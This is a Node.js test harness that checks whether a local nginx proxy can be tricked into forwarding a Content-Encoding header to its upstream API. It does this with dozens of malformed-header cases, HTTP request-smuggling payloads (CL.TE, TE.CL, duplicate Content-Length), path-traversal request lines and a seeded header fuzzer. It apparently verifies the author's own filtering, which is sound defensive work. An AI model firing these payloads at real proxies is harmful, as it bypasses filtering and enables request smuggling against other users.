// usage: node nginx-bypass.mjs <nginxPort> <captureAdminPort> [seed] [randomN]
// A bypass = the upstream received ANY header line that Node would read as Content-Encoding.
import net from 'node:net';
import http from 'node:http';
import zlib from 'node:zlib';
import { prng, sleep } from './crash-lib.mjs';

const port = Number(process.argv[2]);
const admin = Number(process.argv[3]);
const SEED = Number(process.argv[4] ?? 424242);
const N = Number(process.argv[5] ?? 3000);

const dump = async () => (await fetch(`http://127.0.0.1:${admin}/`)).json();
function sendRaw(buffers, wait = 700) {
  return new Promise((resolve) => {
    const s = net.connect(port, '127.0.0.1');
    let got = '';
    let t = setTimeout(done, 4000);
    function done() { clearTimeout(t); s.destroy(); resolve(got); }
    s.on('data', (d) => { got += d.toString('latin1'); clearTimeout(t); t = setTimeout(done, wait); });
    s.on('error', () => undefined);
    s.on('close', done);
    s.on('connect', async () => { for (const b of buffers) { s.write(b); await sleep(5); } });
  });
}
// Parse what the upstream got with Node's OWN HTTP parser: that is what the API would see.
function nodeSees(raw) {
  return new Promise((resolve) => {
    const seen = [];
    const srv = http.createServer((req, res) => { seen.push({ method: req.method, url: req.url, ce: req.headers['content-encoding'] }); req.resume(); res.end(); });
    srv.on('clientError', (e, sock) => { seen.push({ clientError: e.code }); sock.destroy(); });
    srv.listen(0, '127.0.0.1', () => {
      const s = net.connect(srv.address().port, '127.0.0.1');
      s.on('error', () => undefined);
      s.on('data', () => undefined);
      s.on('connect', () => s.write(Buffer.from(raw, 'latin1')));
      setTimeout(() => { s.destroy(); srv.closeAllConnections(); srv.close(); resolve(seen); }, 60);
    });
  });
}

const gz = zlib.gzipSync(Buffer.from('{}'));
const req = (headerLines, { line = 'POST /api/v1/sec-001-probe HTTP/1.1', host = true, body = gz, cl = true, eol = '\r\n' } = {}) => {
  const lines = [line, ...(host ? ['Host: 127.0.0.1'] : []), 'Content-Type: application/json', ...headerLines, ...(cl ? [`Content-Length: ${body.length}`] : []), 'Connection: close'];
  return [Buffer.concat([Buffer.from(lines.join(eol) + eol + eol, 'latin1'), body])];
};
const chunked = (body, trailers = '') => Buffer.concat([Buffer.from(body.length.toString(16) + '\r\n'), body, Buffer.from(`\r\n0\r\n${trailers}\r\n`)]);

const inner = Buffer.from(`POST /api/v1/smuggled HTTP/1.1\r\nHost: a\r\nContent-Encoding: gzip\r\nContent-Length: ${gz.length}\r\n\r\n`);
const cases = {
  control_plain: req([]),
  control_gzip: req(['Content-Encoding: gzip']),
  upper: req(['CONTENT-ENCODING: GZIP']),
  value_zero: req(['Content-Encoding: 0']),
  value_empty: req(['Content-Encoding:']),
  value_spaces: req(['Content-Encoding:      ']),
  zero_then_gzip: req(['Content-Encoding: 0', 'Content-Encoding: gzip']),
  empty_then_gzip: req(['Content-Encoding:', 'Content-Encoding: gzip']),
  gzip_then_empty: req(['Content-Encoding: gzip', 'Content-Encoding:']),
  empty_empty: req(['Content-Encoding:', 'Content-Encoding:']),
  space_before_colon: req(['Content-Encoding : gzip']),
  tab_before_colon: req(['Content-Encoding\t: gzip']),
  leading_space_line: req([' Content-Encoding: gzip']),
  obs_fold_value: req(['Content-Encoding:', ' gzip']),
  obs_fold_tab: req(['Content-Encoding: ', '\tgzip']),
  obs_fold_prev: req(['X-A: 1', ' Content-Encoding: gzip']),
  underscore: req(['Content_Encoding: gzip']),
  lf_only: req(['Content-Encoding: gzip'], { eol: '\n' }),
  lf_inside: req(['X-A: 1\nContent-Encoding: gzip']),
  bare_cr_inside: req(['X-A: 1\rContent-Encoding: gzip']),
  bare_cr_empty_ce: req(['Content-Encoding: \rgzip']),
  cr_cr_lf: req(['Content-Encoding: gzip\r']),
  nul_in_value: req(['Content-Encoding: \x00gzip']),
  nul_in_name: req(['Content-Encoding\x00: gzip']),
  ctl_in_name: req(['Content-Encoding\x0b: gzip']),
  high_byte_name: req(['Content-Encoding\xa0: gzip']),
  dot_in_name: req(['Content.Encoding: gzip']),
  long_value: req([`Content-Encoding: ${'a'.repeat(7000)}`]),
  too_long_value: req([`Content-Encoding: ${'a'.repeat(40000)}`]),
  many_headers_then_ce: req([...Array(900).fill('X-F: 1'), 'Content-Encoding: gzip']),
  multi_host: req(['Host: other', 'Content-Encoding: gzip']),
  http10: req(['Content-Encoding: gzip'], { line: 'POST /api/v1/sec-001-probe HTTP/1.0' }),
  http10_nohost: req(['Content-Encoding: gzip'], { line: 'POST /api/v1/sec-001-probe HTTP/1.0', host: false }),
  http09: [Buffer.from('POST /api/v1/sec-001-probe\r\nContent-Encoding: gzip\r\n\r\n')],
  absolute_uri: req(['Content-Encoding: gzip'], { line: 'POST http://api:3333/api/v1/sec-001-probe HTTP/1.1' }),
  h2c: req(['Upgrade: h2c', 'Connection: Upgrade, HTTP2-Settings', 'HTTP2-Settings: AAMAAABk', 'Content-Encoding: gzip']),
  websocket: req(['Upgrade: websocket', 'Connection: Upgrade', 'Content-Encoding: gzip']),
  h2_preface: [Buffer.from('PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n')],
  expect100: req(['Expect: 100-continue', 'Content-Encoding: gzip']),
  chunked_trailer_ce: [Buffer.concat([Buffer.from('POST /api/v1/sec-001-probe HTTP/1.1\r\nHost: a\r\nContent-Type: application/json\r\nTransfer-Encoding: chunked\r\nTrailer: Content-Encoding\r\nConnection: close\r\n\r\n'), chunked(gz, 'Content-Encoding: gzip\r\n')])],
  chunk_ext: [Buffer.concat([Buffer.from('POST /api/v1/sec-001-probe HTTP/1.1\r\nHost: a\r\nContent-Type: application/json\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n'), Buffer.from(gz.length.toString(16) + ';a="\r\nContent-Encoding: gzip"\r\n'), gz, Buffer.from('\r\n0\r\n\r\n')])],
  te_gzip_chunked: [Buffer.concat([Buffer.from('POST /api/v1/sec-001-probe HTTP/1.1\r\nHost: a\r\nContent-Type: application/json\r\nTransfer-Encoding: gzip, chunked\r\nConnection: close\r\n\r\n'), chunked(gz)])],
  cl_te_smuggle: [Buffer.concat([Buffer.from(`POST /api/v1/a HTTP/1.1\r\nHost: a\r\nContent-Length: ${5 + inner.length + gz.length}\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n`), inner, gz])],
  te_cl_smuggle_obf: [Buffer.concat([Buffer.from(`POST /api/v1/a HTTP/1.1\r\nHost: a\r\nContent-Length: 5\r\nTransfer-Encoding : chunked\r\n\r\n0\r\n\r\n`), inner, gz])],
  te_xchunked: [Buffer.concat([Buffer.from(`POST /api/v1/a HTTP/1.1\r\nHost: a\r\nContent-Length: 5\r\nTransfer-Encoding: xchunked\r\n\r\n0\r\n\r\n`), inner, gz])],
  dup_cl: [Buffer.concat([Buffer.from(`POST /api/v1/a HTTP/1.1\r\nHost: a\r\nContent-Length: 0\r\nContent-Length: ${inner.length + gz.length}\r\n\r\n`), inner, gz])],
  pipelined: [Buffer.concat([Buffer.from('GET /api/v1/a HTTP/1.1\r\nHost: a\r\n\r\n'), ...req(['Content-Encoding: gzip'])])],
  get_cl0_then_smuggled_body: [Buffer.concat([Buffer.from(`GET /api/v1/a HTTP/1.1\r\nHost: a\r\nContent-Length: ${inner.length + gz.length}\r\nConnection: close\r\n\r\n`), inner, gz])],
  location_assets: req(['Content-Encoding: gzip'], { line: 'POST /assets/../api/v1/x HTTP/1.1' }),
  weird_paths: req(['Content-Encoding: gzip'], { line: 'POST //api//v1/%2e%2e/v1/auth/login HTTP/1.1' }),
  hash_path: req(['Content-Encoding: gzip'], { line: 'POST /api/v1/x\\..\\#a HTTP/1.1' }),
};

const results = {};
let bypass = 0;
await dump();
for (const [name, bufs] of Object.entries(cases)) {
  const reply = await sendRaw(bufs, 400);
  await sleep(200);
  const seen = [];
  for (const rec of await dump()) seen.push(...(await nodeSees(rec.data)).map((s) => ({ ...s })));
  const reached = seen.length > 0;
  const ceSeen = seen.filter((s) => s.ce !== undefined && s.ce !== '' && s.ce.toLowerCase() !== 'identity');
  results[name] = { status: (reply.match(/HTTP\/1\.[01] \d{3}/g) ?? []).map((x) => x.slice(-3)).join(','), reached, upstream: seen.map((s) => s.clientError ?? `${s.method} ${s.url} ce=${JSON.stringify(s.ce ?? null)}`) };
  if (ceSeen.length) { bypass++; results[name].CE_REACHED_API = ceSeen.map((s) => s.ce); }
}
for (const [k, v] of Object.entries(results)) console.log(`${k.padEnd(28)} -> ${v.status || '(none)'} | upstream: ${v.upstream.join(' ; ').slice(0, 220) || '-'}${v.CE_REACHED_API ? '   <== CE REACHED' : ''}`);

// Seeded fuzz of the header block.
const rnd = prng(SEED);
const pick = (a) => a[Math.floor(rnd() * a.length)];
const SEPS = [':', ' :', '\t:', ': \r\n ', ':\r\n\t', '\x00:', ':\x00', ': \r', ':\x0b', '::', ':\n ', ' '];
const NAMES = ['Content-Encoding', 'content-encoding', 'Content-Encodinḡ'.slice(0, 15) + 'g', ' Content-Encoding', 'Content_Encoding', 'X-A: 1\r\nContent-Encoding', 'X-A: 1\rContent-Encoding', 'X-A: 1\nContent-Encoding', 'X-A: 1\r\n Content-Encoding', 'Content-\r\nEncoding', 'Content-Encoding\x0c', '\x00Content-Encoding', '\rContent-Encoding', 'X:\x00\r\nContent-Encoding'];
const VALUES = ['gzip', '0', '', ' ', '0, gzip', 'identity', 'br', 'zstd', '\tgzip', 'gzip\x00', '\x00', '"gzip"'];
let fuzzBypass = [];
for (let i = 0; i < N; i += 25) {
  const batch = [];
  for (let k = 0; k < 25; k++) {
    const lines = [];
    const n = 1 + Math.floor(rnd() * 3);
    for (let j = 0; j < n; j++) lines.push(pick(NAMES) + pick(SEPS) + pick(VALUES));
    batch.push({ lines, bufs: req(lines, { eol: rnd() < 0.15 ? '\n' : '\r\n', line: `POST /api/v1/f${i + k} HTTP/1.${rnd() < 0.15 ? 0 : 1}` }) });
  }
  await Promise.all(batch.slice(0, 20).map((b) => sendRaw(b.bufs, 250)));
  await Promise.all(batch.slice(20).map((b) => sendRaw(b.bufs, 250)));
  await sleep(200);
  for (const rec of await dump()) {
    for (const s of await nodeSees(rec.data)) {
      if (s.ce !== undefined && s.ce !== '' && s.ce.toLowerCase() !== 'identity') {
        const idx = Number(/\/f(\d+)/.exec(s.url)?.[1]);
        fuzzBypass.push({ ce: s.ce, lines: batch[idx - i]?.lines, forwardedHead: rec.data.split('\r\n\r\n')[0] });
      }
    }
  }
  if (fuzzBypass.length > 30) break;
}
console.log(`\nnamed cases: ${Object.keys(cases).length}, with a Content-Encoding reaching upstream: ${bypass}`);
const uniq = {};
for (const f of fuzzBypass) uniq[JSON.stringify(f.ce)] ??= f;
console.log(`fuzz (seed ${SEED}, ${N} requests): Content-Encoding reached upstream in ${fuzzBypass.length} cases; distinct values: ${Object.keys(uniq).join(' ')}`);
for (const f of Object.values(uniq).slice(0, 12)) console.log(JSON.stringify(f));
